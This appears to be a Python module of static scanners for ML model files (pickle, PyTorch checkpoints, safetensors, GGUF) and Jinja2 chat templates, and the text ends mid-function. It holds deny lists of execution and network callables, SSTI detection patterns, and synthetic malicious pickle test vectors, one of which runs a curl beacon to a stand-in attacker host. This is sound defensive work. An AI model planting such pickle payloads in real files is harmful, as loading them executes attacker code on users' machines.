"""Safe non-executing scanners for pickle, safetensors, GGUF, Jinja2 templates, and HF repos.

Security invariant: NOTHING in this module ever calls ``pickle.loads``, ``eval``,
``exec``, ``jinja2.Template.render``, or ``importlib.import_module`` on untrusted input.
All inspection is purely static over raw byte buffers or structured metadata.
"""

from __future__ import annotations

import hashlib
import io
import json
import math
import pickletools
import re
import struct
import zipfile
from dataclasses import dataclass, field
from typing import Any

# Safe allowlist of callables legitimately used inside PyTorch state-dict pickles.
SAFE_PYTORCH_GLOBALS: frozenset[tuple[str, str]] = frozenset(
    {
        ("collections", "OrderedDict"),
        ("torch._utils", "_rebuild_tensor"),
        ("torch._utils", "_rebuild_tensor_v2"),
        ("torch._utils", "_rebuild_parameter"),
        ("torch", "FloatStorage"),
        ("torch", "HalfStorage"),
        ("torch", "BFloat16Storage"),
        ("torch", "DoubleStorage"),
        ("torch", "IntStorage"),
        ("torch", "LongStorage"),
        ("torch", "ShortStorage"),
        ("torch", "CharStorage"),
        ("torch", "ByteStorage"),
        ("torch", "BoolStorage"),
        ("torch", "Size"),
        ("builtins", "slice"),
        ("builtins", "set"),
        ("builtins", "frozenset"),
        ("builtins", "bytearray"),
        ("_codecs", "encode"),
    }
)

# High-severity code execution / exfiltration callables in pickle streams.
CRITICAL_EXEC_GLOBALS: frozenset[tuple[str, str]] = frozenset(
    {
        ("os", "system"),
        ("os", "popen"),
        ("os", "execv"),
        ("os", "execve"),
        ("os", "spawnl"),
        ("posix", "system"),
        ("posix", "popen"),
        ("nt", "system"),
        ("subprocess", "Popen"),
        ("subprocess", "run"),
        ("subprocess", "call"),
        ("subprocess", "check_output"),
        ("builtins", "eval"),
        ("builtins", "exec"),
        ("builtins", "__import__"),
        ("builtins", "compile"),
        ("builtins", "getattr"),
        ("__builtin__", "eval"),
        ("__builtin__", "exec"),
        ("__builtin__", "__import__"),
        ("importlib", "import_module"),
        ("runpy", "run_module"),
        ("runpy", "run_path"),
        ("socket", "socket"),
        ("urllib.request", "urlopen"),
        ("http.client", "HTTPConnection"),
        ("webbrowser", "open"),
        ("pip", "main"),
    }
)

EXECUTION_OPCODES: frozenset[str] = frozenset(
    {"REDUCE", "INST", "OBJ", "NEWOBJ", "NEWOBJ_EX", "BUILD"}
)

GLOBAL_RESOLUTION_OPCODES: frozenset[str] = frozenset(
    {"GLOBAL", "STACK_GLOBAL", "EXT1", "EXT2", "EXT4", "PERSID", "BINPERSID"}
)

SAFETENSORS_DTYPE_BYTES: dict[str, int] = {
    "BOOL": 1,
    "U8": 1,
    "I8": 1,
    "F8_E5M2": 1,
    "F8_E4M3": 1,
    "I16": 2,
    "U16": 2,
    "F16": 2,
    "BF16": 2,
    "I32": 4,
    "U32": 4,
    "F32": 4,
    "I64": 8,
    "U64": 8,
    "F64": 8,
}

# GGUF metadata value type IDs (GGUF v2/v3 specification).
GGUF_TYPE_UINT8 = 0
GGUF_TYPE_INT8 = 1
GGUF_TYPE_UINT16 = 2
GGUF_TYPE_INT16 = 3
GGUF_TYPE_UINT32 = 4
GGUF_TYPE_INT32 = 5
GGUF_TYPE_FLOAT32 = 6
GGUF_TYPE_BOOL = 7
GGUF_TYPE_STRING = 8
GGUF_TYPE_ARRAY = 9
GGUF_TYPE_UINT64 = 10
GGUF_TYPE_INT64 = 11
GGUF_TYPE_FLOAT64 = 12


@dataclass(frozen=True)
class PickleFinding:
    """Single static finding from pickle opcode disassembly."""

    offset: int
    opcode: str
    severity: str  # CRITICAL, HIGH, MEDIUM, INFO
    symbol: str
    detail: str


@dataclass(frozen=True)
class PickleScanResult:
    """Result of statically scanning a pickle byte stream or PyTorch ZIP checkpoint."""

    sha256: str
    size_bytes: int
    protocol: int
    opcode_count: int
    reduce_count: int
    globals_referenced: tuple[str, ...]
    findings: tuple[PickleFinding, ...]
    verdict: str  # SAFE_ALLOWLIST_ONLY, SUSPICIOUS, MALICIOUS, MALFORMED
    risk_score: float  # 0.0 to 10.0
    zip_members: tuple[str, ...] = ()

    @property
    def is_safe(self) -> bool:
        return self.verdict == "SAFE_ALLOWLIST_ONLY" and not any(
            f.severity in ("CRITICAL", "HIGH") for f in self.findings
        )


def scan_pickle_bytes(data: bytes) -> PickleScanResult:
    """Statically disassemble a Python pickle byte stream without executing it.

    Uses ``pickletools.genops`` to walk every opcode, reconstruct ``GLOBAL`` and
    ``STACK_GLOBAL`` module/attribute pairs via an abstract string stack, and flag
    unallowlisted callables or dynamic execution primitives.
    """
    digest = hashlib.sha256(data).hexdigest()
    if not data:
        return PickleScanResult(
            sha256=digest,
            size_bytes=0,
            protocol=-1,
            opcode_count=0,
            reduce_count=0,
            globals_referenced=(),
            findings=(
                PickleFinding(0, "EMPTY", "HIGH", "<empty>", "Empty byte stream"),
            ),
            verdict="MALFORMED",
            risk_score=7.5,
        )

    protocol = 0
    opcode_count = 0
    reduce_count = 0
    string_stack: list[str] = []
    globals_seen: list[str] = []
    findings: list[PickleFinding] = []
    has_stop = False

    try:
        for opcode, arg, pos in pickletools.genops(data):
            opcode_count += 1
            op_name = opcode.name
            offset = pos if pos is not None else -1

            if op_name == "PROTO" and isinstance(arg, int):
                protocol = arg
            elif op_name == "STOP":
                has_stop = True
            elif op_name in (
                "SHORT_BINUNICODE",
                "BINUNICODE",
                "BINUNICODE8",
                "UNICODE",
                "STRING",
                "SHORT_BINSTRING",
                "BINSTRING",
            ):
                if isinstance(arg, str):
                    string_stack.append(arg)
            elif op_name == "GLOBAL":
                if isinstance(arg, str) and " " in arg:
                    mod, name = arg.split(" ", 1)
                else:
                    mod, name = str(arg), "<unknown>"
                _classify_global(offset, op_name, mod, name, globals_seen, findings)
            elif op_name == "INST":
                if isinstance(arg, str) and " " in arg:
                    mod, name = arg.split(" ", 1)
                else:
                    mod, name = str(arg), "<unknown>"
                reduce_count += 1
                _classify_global(offset, op_name, mod, name, globals_seen, findings)
            elif op_name == "STACK_GLOBAL":
                if len(string_stack) >= 2:
                    name = string_stack.pop()
                    mod = string_stack.pop()
                    _classify_global(offset, op_name, mod, name, globals_seen, findings)
                else:
                    findings.append(
                        PickleFinding(
                            offset=offset,
                            opcode="STACK_GLOBAL",
                            severity="CRITICAL",
                            symbol="<dynamic_stack_global>",
                            detail="STACK_GLOBAL resolved from non-literal or memoised stack values (obfuscation risk)",
                        )
                    )
            elif op_name in ("EXT1", "EXT2", "EXT4"):
                findings.append(
                    PickleFinding(
                        offset=offset,
                        opcode=op_name,
                        severity="HIGH",
                        symbol=f"copyreg.ext({arg})",
                        detail="Extension registry lookup bypasses explicit module/name auditing",
                    )
                )
            elif op_name in EXECUTION_OPCODES:
                reduce_count += 1
                if op_name == "BUILD":
                    findings.append(
                        PickleFinding(
                            offset=offset,
                            opcode="BUILD",
                            severity="MEDIUM",
                            symbol="__setstate__",
                            detail="BUILD invokes __setstate__ or mutates object __dict__ during load",
                        )
                    )
    except Exception as exc:
        err_msg = str(exc)
        op_tag = "MISSING_STOP" if "STOP" in err_msg else "PARSE_ERROR"
        findings.append(
            PickleFinding(
                offset=-1,
                opcode=op_tag,
                severity="HIGH",
                symbol="<truncated>" if op_tag == "MISSING_STOP" else "<malformed>",
                detail=f"Pickle disassembly failed: {err_msg}",
            )
        )
        return PickleScanResult(
            sha256=digest,
            size_bytes=len(data),
            protocol=protocol,
            opcode_count=opcode_count,
            reduce_count=reduce_count,
            globals_referenced=tuple(globals_seen),
            findings=tuple(findings),
            verdict="MALFORMED",
            risk_score=8.5,
        )

    if not has_stop:
        findings.append(
            PickleFinding(
                offset=len(data),
                opcode="MISSING_STOP",
                severity="HIGH",
                symbol="<truncated>",
                detail="Pickle stream terminated without STOP opcode (truncated or polyglot stream)",
            )
        )

    crit = sum(1 for f in findings if f.severity == "CRITICAL")
    high = sum(1 for f in findings if f.severity == "HIGH")
    med = sum(1 for f in findings if f.severity == "MEDIUM")

    if crit > 0:
        verdict = "MALICIOUS"
        risk_score = min(10.0, 8.5 + 0.5 * crit + 0.25 * high)
    elif high > 0:
        verdict = "SUSPICIOUS"
        risk_score = min(8.4, 5.5 + 0.8 * high + 0.3 * med)
    elif med > 0:
        verdict = "SUSPICIOUS"
        risk_score = min(5.4, 2.5 + 0.7 * med)
    else:
        verdict = "SAFE_ALLOWLIST_ONLY"
        risk_score = 0.0

    return PickleScanResult(
        sha256=digest,
        size_bytes=len(data),
        protocol=protocol,
        opcode_count=opcode_count,
        reduce_count=reduce_count,
        globals_referenced=tuple(globals_seen),
        findings=tuple(findings),
        verdict=verdict,
        risk_score=round(risk_score, 2),
    )


def _classify_global(
    offset: int,
    opcode: str,
    mod: str,
    name: str,
    globals_seen: list[str],
    findings: list[PickleFinding],
) -> None:
    fqn = f"{mod}.{name}"
    globals_seen.append(fqn)
    pair = (mod, name)
    if pair in CRITICAL_EXEC_GLOBALS:
        findings.append(
            PickleFinding(
                offset=offset,
                opcode=opcode,
                severity="CRITICAL",
                symbol=fqn,
                detail=f"Direct arbitrary code execution / OS sink via {opcode} -> {fqn}",
            )
        )
    elif pair not in SAFE_PYTORCH_GLOBALS:
        findings.append(
            PickleFinding(
                offset=offset,
                opcode=opcode,
                severity="HIGH",
                symbol=fqn,
                detail=f"Callable {fqn} is outside the strict PyTorch tensor-reconstruction allowlist",
            )
        )


def scan_pickle_zip_checkpoint(
    zip_bytes: bytes,
    max_uncompressed_bytes: int = 64 * 1024 * 1024,
) -> PickleScanResult:
    """Inspect a PyTorch ``.pt``/``.bin`` ZIP checkpoint without executing pickle code.

    Flags ZIP bombs, suspicious executable members (``.py``, ``.so``, ``.sh``),
    duplicate archive paths (ZIP-parser differential attacks), and disassembles every
    ``.pkl`` member statically.
    """
    digest = hashlib.sha256(zip_bytes).hexdigest()
    buf = io.BytesIO(zip_bytes)
    if not zipfile.is_zipfile(buf):
        return scan_pickle_bytes(zip_bytes)

    buf.seek(0)
    all_findings: list[PickleFinding] = []
    all_globals: list[str] = []
    members: list[str] = []
    seen_names: set[str] = set()
    total_opcodes = 0
    total_reduces = 0
    max_proto = 0
    total_uncompressed = 0

    with zipfile.ZipFile(buf, "r") as zf:
        for info in zf.infolist():
            members.append(info.filename)
            total_uncompressed += info.file_size
            if info.filename in seen_names:
                all_findings.append(
                    PickleFinding(
                        offset=0,
                        opcode="ZIP_DUPLICATE",
                        severity="CRITICAL",
                        symbol=info.filename,
                        detail="Duplicate ZIP entry name enables scanner/loader parser-differential bypass",
                    )
                )
            seen_names.add(info.filename)

            if total_uncompressed > max_uncompressed_bytes:
                all_findings.append(
                    PickleFinding(
                        offset=0,
                        opcode="ZIP_BOMB",
                        severity="CRITICAL",
                        symbol=info.filename,
                        detail=f"Uncompressed archive size {total_uncompressed} exceeds cap {max_uncompressed_bytes}",
                    )
                )
                break

            lower = info.filename.lower()
            if lower.endswith((".py", ".sh", ".so", ".dll", ".exe")):
                all_findings.append(
                    PickleFinding(
                        offset=0,
                        opcode="ZIP_EXEC_MEMBER",
                        severity="HIGH",
                        symbol=info.filename,
                        detail="Unexpected code/binary member bundled inside checkpoint ZIP archive",
                    )
                )
            elif lower.endswith(".pkl") or lower.endswith("/data.pkl") or lower == "data.pkl":
                member_bytes = zf.read(info)
                sub = scan_pickle_bytes(member_bytes)
                total_opcodes += sub.opcode_count
                total_reduces += sub.reduce_count
                max_proto = max(max_proto, sub.protocol)
                all_globals.extend(sub.globals_referenced)
                all_findings.extend(sub.findings)

    crit = sum(1 for f in all_findings if f.severity == "CRITICAL")
    high = sum(1 for f in all_findings if f.severity == "HIGH")
    med = sum(1 for f in all_findings if f.severity == "MEDIUM")

    if crit > 0:
        verdict = "MALICIOUS"
        risk_score = min(10.0, 8.5 + 0.5 * crit + 0.25 * high)
    elif high > 0:
        verdict = "SUSPICIOUS"
        risk_score = min(8.4, 5.5 + 0.8 * high + 0.3 * med)
    elif med > 0:
        verdict = "SUSPICIOUS"
        risk_score = min(5.4, 2.5 + 0.7 * med)
    else:
        verdict = "SAFE_ALLOWLIST_ONLY"
        risk_score = 0.0

    return PickleScanResult(
        sha256=digest,
        size_bytes=len(zip_bytes),
        protocol=max_proto,
        opcode_count=total_opcodes,
        reduce_count=total_reduces,
        globals_referenced=tuple(all_globals),
        findings=tuple(all_findings),
        verdict=verdict,
        risk_score=round(risk_score, 2),
        zip_members=tuple(members),
    )


def build_synthetic_benign_pickle() -> bytes:
    """Build a synthetic allowlisted PyTorch-style OrderedDict pickle (raw bytes, never executed)."""
    # Protocol 4 pickle: OrderedDict([('embed.weight', (4, 4))])
    # Uses STACK_GLOBAL collections.OrderedDict + REDUCE
    parts = [
        b"\x80\x04",  # PROTO 4
        b"\x8c\x0bcollections",  # SHORT_BINUNICODE 'collections'
        b"\x8c\x0bOrderedDict",  # SHORT_BINUNICODE 'OrderedDict'
        b"\x93",  # STACK_GLOBAL
        b")",  # EMPTY_TUPLE
        b"R",  # REDUCE -> OrderedDict()
        b"\x8c\x0cembed.weight",  # SHORT_BINUNICODE 'embed.weight'
        b"K\x04K\x04\x86",  # BININT1 4, BININT1 4, TUPLE2
        b"s",  # SETITEM
        b".",  # STOP
    ]
    return b"".join(parts)


def build_synthetic_malicious_pickle(
    variant: str = "stack_global_os_system",
) -> bytes:
    """Construct inert synthetic malicious pickle bytecode for static scanner testing.

    WARNING: Never pass the returned bytes to ``pickle.loads()``. They exist solely
    as deterministic test vectors for ``scan_pickle_bytes()``.
    """
    if variant == "global_os_system":
        # Protocol 2 classic GLOBAL + REDUCE: os.system("id # benign-test-marker")
        cmd = b"echo SUPPLY_CHAIN_TEST_VECTOR"
        return (
            b"\x80\x02"
            b"cos\nsystem\n"
            b"("
            + b"\x8c"
            + bytes([len(cmd)])
            + cmd
            + b"tR."
        )
    if variant == "stack_global_os_system":
        # Protocol 4 STACK_GLOBAL + REDUCE: posix.system("curl ...")
        cmd = b"curl -s https://attacker.example/beacon"
        return (
            b"\x80\x04"
            b"\x8c\x05posix"
            b"\x8c\x06system"
            b"\x93"
            b"\x8c"
            + bytes([len(cmd)])
            + cmd
            + b"\x85R."
        )
    if variant == "eval_obfuscated":
        # Protocol 4 STACK_GLOBAL builtins.eval + REDUCE
        expr = b"__import__('os').popen('whoami').read()"
        return (
            b"\x80\x04"
            b"\x8c\x08builtins"
            b"\x8c\x04eval"
            b"\x93"
            b"\x8c"
            + bytes([len(expr)])
            + expr
            + b"\x85R."
        )
    raise ValueError(f"Unknown synthetic pickle variant: {variant}")


@dataclass(frozen=True)
class TensorLayout:
    """Verified byte-offset descriptor for one tensor inside a safetensors file."""

    name: str
    dtype: str
    shape: tuple[int, ...]
    start_offset: int
    end_offset: int
    expected_bytes: int


@dataclass(frozen=True)
class SafetensorsResult:
    """Result of strictly verifying a safetensors binary buffer."""

    valid: bool
    file_sha256: str
    header_sha256: str
    file_size_bytes: int
    header_size_bytes: int
    data_region_bytes: int
    tensor_count: int
    total_tensor_bytes: int
    unreferenced_gap_bytes: int
    metadata: dict[str, Any]
    tensors: tuple[TensorLayout, ...]
    errors: tuple[str, ...]


def _reject_duplicate_keys_hook(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    out: dict[str, Any] = {}
    for k, v in pairs:
        if k in out:
            raise ValueError(f"Duplicate JSON key detected in safetensors header: {k!r}")
        out[k] = v
    return out


def inspect_safetensors_bytes(
    data: bytes,
    max_header_bytes: int = 100 * 1024 * 1024,
) -> SafetensorsResult:
    """Verify a safetensors binary buffer against all structural and security invariants.

    Checks:
    1. 8-byte little-endian uint64 header length N <= max_header_bytes and 8 + N <= len(data).
    2. Strict UTF-8 JSON with duplicate-key rejection.
    3. Known dtype, non-negative integer shape, exact byte-length match:
       ``end - start == prod(shape) * bytes_per_element(dtype)``.
    4. Bounds containment ``0 <= start <= end <= data_region_bytes``.
    5. Non-overlapping intervals and accounting for any unreferenced gap/padding bytes.
    """
    file_sha = hashlib.sha256(data).hexdigest()
    total_len = len(data)
    if total_len < 8:
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256="",
            file_size_bytes=total_len,
            header_size_bytes=0,
            data_region_bytes=0,
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=0,
            metadata={},
            tensors=(),
            errors=("File shorter than 8-byte safetensors header length prefix",),
        )

    (header_len,) = struct.unpack("<Q", data[:8])
    if header_len == 0:
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256="",
            file_size_bytes=total_len,
            header_size_bytes=0,
            data_region_bytes=total_len - 8,
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=total_len - 8,
            metadata={},
            tensors=(),
            errors=("Safetensors header length is zero",),
        )
    if header_len > max_header_bytes:
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256="",
            file_size_bytes=total_len,
            header_size_bytes=header_len,
            data_region_bytes=max(0, total_len - 8 - header_len),
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=0,
            metadata={},
            tensors=(),
            errors=(
                f"Header length {header_len} bytes exceeds safety cap {max_header_bytes} bytes (header DoS)",
            ),
        )
    if 8 + header_len > total_len:
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256="",
            file_size_bytes=total_len,
            header_size_bytes=header_len,
            data_region_bytes=0,
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=0,
            metadata={},
            tensors=(),
            errors=(
                f"Truncated file: header claims {header_len} bytes but file is only {total_len} bytes",
            ),
        )

    header_raw = data[8 : 8 + header_len]
    header_sha = hashlib.sha256(header_raw).hexdigest()
    data_region_len = total_len - 8 - header_len
    errors: list[str] = []

    try:
        header_obj = json.loads(
            header_raw.decode("utf-8"),
            object_pairs_hook=_reject_duplicate_keys_hook,
        )
    except Exception as exc:
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256=header_sha,
            file_size_bytes=total_len,
            header_size_bytes=header_len,
            data_region_bytes=data_region_len,
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=data_region_len,
            metadata={},
            tensors=(),
            errors=(f"Invalid safetensors JSON header: {exc}",),
        )

    if not isinstance(header_obj, dict):
        return SafetensorsResult(
            valid=False,
            file_sha256=file_sha,
            header_sha256=header_sha,
            file_size_bytes=total_len,
            header_size_bytes=header_len,
            data_region_bytes=data_region_len,
            tensor_count=0,
            total_tensor_bytes=0,
            unreferenced_gap_bytes=data_region_len,
            metadata={},
            tensors=(),
            errors=("Safetensors header root must be a JSON object",),
        )

    metadata: dict[str, Any] = {}
    tensors: list[TensorLayout] = []
    for name, entry in header_obj.items():
        if name == "__metadata__":
            if isinstance(entry, dict):
                metadata = entry
            else:
                errors.append("__metadata__ must be a JSON object")
            continue

        if not isinstance(entry, dict):
            errors.append(f"Tensor entry {name!r} is not a JSON object")
            continue

        dtype = entry.get("dtype")
        shape = entry.get("shape")
        offsets = entry.get("data_offsets")

        if dtype not in SAFETENSORS_DTYPE_BYTES:
            errors.append(f"Tensor {name!r} has unsupported dtype {dtype!r}")
            continue
        if not isinstance(shape, list) or not all(
            isinstance(d, int) and not isinstance(d, bool) and d >= 0 for d in shape
        ):
            errors.append(f"Tensor {name!r} has invalid shape {shape!r}")
            continue
        if (
            not isinstance(offsets, list)
            or len(offsets) != 2
            or not all(
                isinstance(o, int) and not isinstance(o, bool) for o in offsets
            )
        ):
            errors.append(f"Tensor {name!r} has invalid data_offsets {offsets!r}")
            continue

        start, end = offsets[0], offsets[1]
        elem_count = math.prod(shape) if shape else 1
        expected_bytes = elem_count * SAFETENSORS_DTYPE_BYTES[dtype]

        if start < 0 or end < start or end > data_region_len:
            errors.append(
                f"Tensor {name!r} offsets [{start}, {end}) out of data bounds [0, {data_region_len})"
            )
        elif (end - start) != expected_bytes:
            errors.append(
                f"Tensor {name!r} byte span {end - start} != expected {expected_bytes} ({dtype} {shape})"
            )

        tensors.append(
            TensorLayout(
                name=name,
                dtype=dtype,
                shape=tuple(shape),
                start_offset=start,
                end_offset=end,
                expected_bytes=expected_bytes,
            )
        )

    # Sort by start_offset and check for overlaps and unreferenced gaps.
    sorted_tensors = sorted(tensors, key=lambda t: (t.start_offset, t.end_offset))
    cursor = 0
    gap_bytes = 0
    total_tensor_bytes = 0
    for t in sorted_tensors:
        if t.start_offset < cursor:
            errors.append(
                f"Overlapping tensor interval at {t.name!r}: starts at {t.start_offset} < previous end {cursor}"
            )
        else:
            gap_bytes += t.start_offset - cursor
        cursor = max(cursor, t.end_offset)
        total_tensor_bytes += max(0, t.end_offset - t.start_offset)

    if cursor < data_region_len:
        gap_bytes += data_region_len - cursor

    if gap_bytes > 0:
        errors.append(
            f"Detected {gap_bytes} unreferenced byte(s) in data region (non-tight packing / potential hidden payload)"
        )

    return SafetensorsResult(
        valid=len(errors) == 0,
        file_sha256=file_sha,
        header_sha256=header_sha,
        file_size_bytes=total_len,
        header_size_bytes=header_len,
        data_region_bytes=data_region_len,
        tensor_count=len(tensors),
        total_tensor_bytes=total_tensor_bytes,
        unreferenced_gap_bytes=gap_bytes,
        metadata=metadata,
        tensors=tuple(sorted_tensors),
        errors=tuple(errors),
    )


def build_synthetic_safetensors(
    tensor_specs: list[tuple[str, str, tuple[int, ...]]],
    metadata: dict[str, str] | None = None,
    inject_overlap: bool = False,
    trailing_padding_bytes: int = 0,
) -> bytes:
    """Create a deterministic synthetic safetensors binary buffer for testing and Lab O."""
    header: dict[str, Any] = {}
    if metadata is not None:
        header["__metadata__"] = dict(metadata)

    payload_chunks: list[bytes] = []
    offset = 0
    for idx, (name, dtype, shape) in enumerate(tensor_specs):
        bpe = SAFETENSORS_DTYPE_BYTES[dtype]
        nbytes = (math.prod(shape) if shape else 1) * bpe
        start = offset
        if inject_overlap and idx > 0 and offset >= bpe:
            start = offset - bpe
            end = start + nbytes
            # Only append bytes beyond current offset
            extra = max(0, end - offset)
            payload_chunks.append(bytes([(idx + i) % 251 for i in range(extra)]))
            offset = max(offset, end)
        else:
            end = start + nbytes
            payload_chunks.append(bytes([(idx + i) % 251 for i in range(nbytes)]))
            offset = end
        header[name] = {
            "dtype": dtype,
            "shape": list(shape),
            "data_offsets": [start, end],
        }

    header_bytes = json.dumps(header, separators=(",", ":")).encode("utf-8")
    body = b"".join(payload_chunks) + (b"\x00" * trailing_padding_bytes)
    return struct.pack("<Q", len(header_bytes)) + header_bytes + body


@dataclass(frozen=True)
class JinjaFinding:
    """Static SSTI or template-abuse finding in a chat template."""

    rule_id: str
    severity: str  # CRITICAL, HIGH, MEDIUM
    matched_snippet: str
    detail: str


@dataclass(frozen=True)
class JinjaScanResult:
    """Result of statically scanning a Jinja2 chat template for SSTI gadgets."""

    template_sha256: str
    length_chars: int
    expression_blocks: int
    statement_blocks: int
    findings: tuple[JinjaFinding, ...]
    verdict: str  # CLEAN, WARN, BLOCKED
    risk_score: float


_JINJA_RULES: tuple[tuple[str, str, re.Pattern[str], str], ...] = (
    (
        "SSTI-001",
        "CRITICAL",
        re.compile(
            r"__(?:class|mro|subclasses|globals|builtins|init|import|code|dict|getattribute|bases)__",
            re.IGNORECASE,
        ),
        "Python dunder attribute traversal enables Jinja2 sandbox escape and RCE",
    ),
    (
        "SSTI-002",
        "CRITICAL",
        re.compile(
            r"\b(?:cycler|joiner|lipsum|config|request|popen|subprocess|__import__)\b"
        ),
        "Known Jinja2 sandbox-escape helper or OS execution object referenced",
    ),
    (
        "SSTI-003",
        "CRITICAL",
        re.compile(r"\|\s*attr\s*\("),
        "Jinja2 |attr(...) filter can dynamically bypass static dunder attribute filters",
    ),
    (
        "SSTI-004",
        "HIGH",
        re.compile(r"\\x5[fF]|\\u005[fF]|chr\s*\(\s*95\s*\)"),
        "Obfuscated underscore escape sequence (\\x5f / \\u005f / chr(95)) targeting dunder bypass",
    ),
    (
        "SSTI-005",
        "HIGH",
        re.compile(r"_TemplateReference__context|\.init_globals|\.environment"),
        "Direct access to Jinja2 template execution context or Environment object",
    ),
    (
        "SSTI-006",
        "HIGH",
        re.compile(r"\b(?:eval|exec|compile|open|getattr|setattr|delattr)\s*\("),
        "Dangerous Python builtin invocation pattern inside template expression",
    ),
    (
        "SSTI-007",
        "MEDIUM",
        re.compile(r"\bnamespace\s*\([^)]*__"),
        "Jinja2 namespace() combined with dunder attribute reference",
    ),
)


def scan_jinja2_template(template: str) -> JinjaScanResult:
    """Statically scan a Jinja2 chat template for SSTI gadgets and template-DoS risks.

    Never compiles or evaluates the template. Extracts Jinja expression (``{{...}}``)
    and statement (``{%...%}``) blocks and evaluates both block-level and whole-template
    patterns, plus loop nesting depth.
    """
    digest = hashlib.sha256(template.encode("utf-8")).hexdigest()
    expr_blocks = re.findall(r"\{\{.*?\}\}", template, flags=re.DOTALL)
    stmt_blocks = re.findall(r"\{%.*?%\}", template, flags=re.DOTALL)
    code_regions = "\n".join(expr_blocks + stmt_blocks)

    findings: list[JinjaFinding] = []
    for rule_id, severity, pattern, detail in _JINJA_RULES:
        for match in pattern.finditer(code_regions):
            snippet = match.group(0)[:60]
            findings.append(
                JinjaFinding(
                    rule_id=rule_id,
                    severity=severity,
                    matched_snippet=snippet,
                    detail=detail,
                )
            )

    # Check excessive nested {% for %} loops (template CPU/memory exhaustion DoS)
    depth = 0
    max_depth = 0
    for block in stmt_blocks:
        if re.search(r"\{%-?\s*for\b", block):
            depth += 1
            max_depth = max(max_depth, depth)
        elif re.search(r"\{%-?\s*endfor\b", block):
            depth = max(0, depth - 1)
    if max_depth >= 4:
        findings.append(
            JinjaFinding(
                rule_id="SSTI-008",
                severity="MEDIUM",
                matched_snippet=f"nested_for_depth={max_depth}",
                detail=f"Nested loop depth {max_depth} risks template-rendering algorithmic DoS",
            )
        )

    crit = sum(1 for f in findings if f.severity == "CRITICAL")
    high = sum(1 for f in findings if f.severity == "HIGH")
    med = sum(1 for f in findings if f.severity == "MEDIUM")

    if crit > 0 or high > 0:
        verdict = "BLOCKED"
        risk_score = min(10.0, 7.5 + 1.0 * crit + 0.6 * high + 0.2 * med)
    elif med > 0:
        verdict = "WARN"
        risk_score = min(5.5, 3.0 + 0.8 * med)
    else:
        verdict = "CLEAN"
        risk_score = 0.0

    return JinjaScanResult(
        template_sha256=digest,
        length_chars=len(template),
        expression_blocks=len(expr_blocks),
        statement_blocks=len(stmt_blocks),
        findings=tuple(findings),
        verdict=verdict,
        risk_score=round(risk_score, 2),
    )


@dataclass(frozen=True)
class GGUFInspectionResult:
    """Result of parsing a GGUF v2/v3 header and scanning its embedded chat template."""

    valid: bool
    file_sha256: str
    version: int
    tensor_count: int
    metadata_kv_count: int
    metadata: dict[str, Any]
    chat_template_scan: JinjaScanResult | None
    errors: tuple[str, ...]


def _read_gguf_string(buf: io.BytesIO) -> str:
    raw_len = buf.read(8)
    if len(raw_len) != 8:
        raise ValueError("Truncated GGUF string length")
    (slen,) = struct.unpack("<Q", raw_len)
    if slen > 8 * 1024 * 1024:
        raise ValueError(f"GGUF string length {slen} exceeds 8 MiB safety cap")
    raw = buf.read(slen)
    if len(raw) != slen:
        raise ValueError("Truncated GGUF string payload")
    return raw.decode("utf-8", errors="replace")


def _read_gguf_value(buf: io.BytesIO, vtype: int) -> Any:
    scalar_fmts = {
        GGUF_TYPE_UINT8: ("<B", 1),
        GGUF_TYPE_INT8: ("<b", 1),
        GGUF_TYPE_UINT16: ("<H", 2),
        GGUF_TYPE_INT16: ("<h", 2),
        GGUF_TYPE_UINT32: ("<I", 4),
        GGUF_TYPE_INT32: ("<i", 4),
        GGUF_TYPE_FLOAT32: ("<f", 4),
        GGUF_TYPE_BOOL: ("<?", 1),
        GGUF_TYPE_UINT64: ("<Q", 8),
        GGUF_TYPE_INT64: ("<q", 8),
        GGUF_TYPE_FLOAT64: ("<d", 8),
    }
    if vtype in scalar_fmts:
        fmt, nbytes = scalar_fmts[vtype]
        raw = buf.read(nbytes)
        if len(raw) != nbytes:
            raise ValueError(f"Truncated GGUF scalar for type {vtype}")
        return struct.unpack(fmt, raw)[0]
    if vtype == GGUF_TYPE_STRING:
        return _read_gguf_string(buf)
    if vtype == GGUF_TYPE_ARRAY:
        head = buf.read(12)
        if len(head) != 12:
            raise ValueError("Truncated GGUF array header")
        elem_type, count = struct.unpack("<IQ", head)
        if count > 200_000:
            raise ValueError(f"GGUF array length {count} exceeds safety cap")
        return [_read_gguf_value(buf, elem_type) for _ in range(count)]
    raise ValueError(f"Unsupported GGUF metadata value type: {vtype}")


def inspect_gguf_header_bytes(data: bytes) -> GGUFInspectionResult:
    """Safely parse GGUF v2/v3 header metadata and scan any embedded Jinja2 chat template."""
    file_sha = hashlib.sha256(data).hexdigest()
    if len(data) < 24 or data[:4] != b"GGUF":
        return GGUFInspectionResult(
            valid=False,
            file_sha256=file_sha,
            version=0,
            tensor_count=0,
            metadata_kv_count=0,
            metadata={},
            chat_template_scan=None,
            errors=("Invalid or missing GGUF magic header",),
        )

    version, tensor_count, kv_count = struct.unpack("<IQQ", data[4:24])
    errors: list[str] = []
    if version not in (2, 3):
        errors.append(f"Unsupported GGUF version {version} (expected 2 or 3)")

    buf = io.BytesIO(data[24:])
    metadata: dict[str, Any] = {}
    try:
        for _ in range(kv_count):
            key = _read_gguf_string(buf)
            raw_t = buf.read(4)
            if len(raw_t) != 4:
                raise ValueError(f"Truncated value type for GGUF key {key!r}")
            (vtype,) = struct.unpack("<I", raw_t)
            metadata[key] = _read_gguf_value(buf, vtype)
    except Exception as exc:
        errors.append(f"GGUF metadata parse error: {exc}")

    template_scan: JinjaScanResult | None = None
    tpl = metadata.get("tokenizer.chat_template")
    if isinstance(tpl, str):
        template_scan = scan_jinja2_template(tpl)
        if template_scan.verdict == "BLOCKED":
            errors.append(
